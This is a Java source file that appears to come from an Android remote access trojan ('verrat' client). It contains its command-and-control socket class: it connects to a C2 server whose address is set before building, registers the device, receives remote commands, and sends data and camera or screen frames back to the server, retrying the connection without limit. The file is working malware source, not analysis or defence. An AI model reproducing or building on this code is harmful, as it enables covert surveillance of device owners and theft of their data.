package com.verrat.client.utils;

import android.util.Log;
import org.json.JSONArray;
import org.json.JSONObject;
import java.net.URI;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;

/**
 * Wraps Socket.IO client.
 * C2_URL: change to your server address before building,
 * or inject via builder/build.py --c2 flag.
 */
public class SocketClient {

    private static final String TAG = "SocketClient";

    // ★ Set your C2 server URL here
    public static final String C2_URL = "http://YOUR_C2_IP:5000";

    public interface CommandCallback {
        void onCommand(String cmd, JSONObject args);
    }

    private Socket         socket;
    private final CommandCallback callback;
    private final JSONObject      registerPayload;
    // latch released on disconnect so connect() unblocks cleanly
    private final CountDownLatch  disconnectLatch = new CountDownLatch(1);

    public SocketClient(String url, JSONObject registerPayload, CommandCallback callback) {
        this.registerPayload = registerPayload;
        this.callback        = callback;
        try {
            IO.Options opts = new IO.Options();
            opts.reconnection         = true;
            opts.reconnectionAttempts = Integer.MAX_VALUE;
            opts.reconnectionDelay    = 5000;
            opts.timeout              = 20000;
            socket = IO.socket(url, opts);
        } catch (Exception e) {
            Log.e(TAG, "Socket init error: " + e.getMessage());
        }
    }

    /**
     * Registers event listeners and blocks the calling thread
     * until the socket disconnects (or is disconnected externally).
     */
    public void connect() {
        if (socket == null) return;

        socket.on(Socket.EVENT_CONNECT, args -> {
            Log.d(TAG, "Connected to C2");
            socket.emit("register", registerPayload);
        });

        socket.on("registered", args ->
            Log.d(TAG, "Registered: " + args[0]));

        socket.on("command", args -> {
            try {
                JSONObject payload = (JSONObject) args[0];
                String     cmd     = payload.optString("cmd");
                JSONObject cmdArgs = payload.optJSONObject("args");
                if (cmdArgs == null) cmdArgs = new JSONObject();
                callback.onCommand(cmd, cmdArgs);
            } catch (Exception e) {
                Log.e(TAG, "Command parse error: " + e.getMessage());
            }
        });

        socket.on(Socket.EVENT_DISCONNECT, args -> {
            Log.d(TAG, "Disconnected from C2");
            disconnectLatch.countDown();
        });

        socket.on(Socket.EVENT_CONNECT_ERROR, args ->
            Log.e(TAG, "Connect error"));

        socket.connect();

        // Block until disconnect event fires (instead of polling)
        try {
            disconnectLatch.await();
        } catch (InterruptedException ignored) {
            Thread.currentThread().interrupt();
        }
    }

    /** Send a typed data payload to C2. */
    public void emitData(String type, Object data) {
        if (socket == null || !socket.connected()) return;
        try {
            JSONObject payload = new JSONObject();
            payload.put("type", type);
            payload.put("data", data);
            socket.emit("data", payload);
        } catch (Exception e) {
            Log.e(TAG, "emitData error: " + e.getMessage());
        }
    }

    /** Send a raw camera/screen frame (base64 JPEG). */
    public void emitFrame(String event, String base64Frame) {
        if (socket == null || !socket.connected()) return;
        try {
            JSONObject payload = new JSONObject();
            payload.put("frame", base64Frame);
            socket.emit(event, payload);
        } catch (Exception e) {
            Log.e(TAG, "emitFrame error: " + e.getMessage());
        }
    }

    public void disconnect() {
        if (socket != null) {
            socket.disconnect();
            socket.off();
        }
    }

    public boolean isConnected() {
        return socket != null && socket.connected();
    }
}
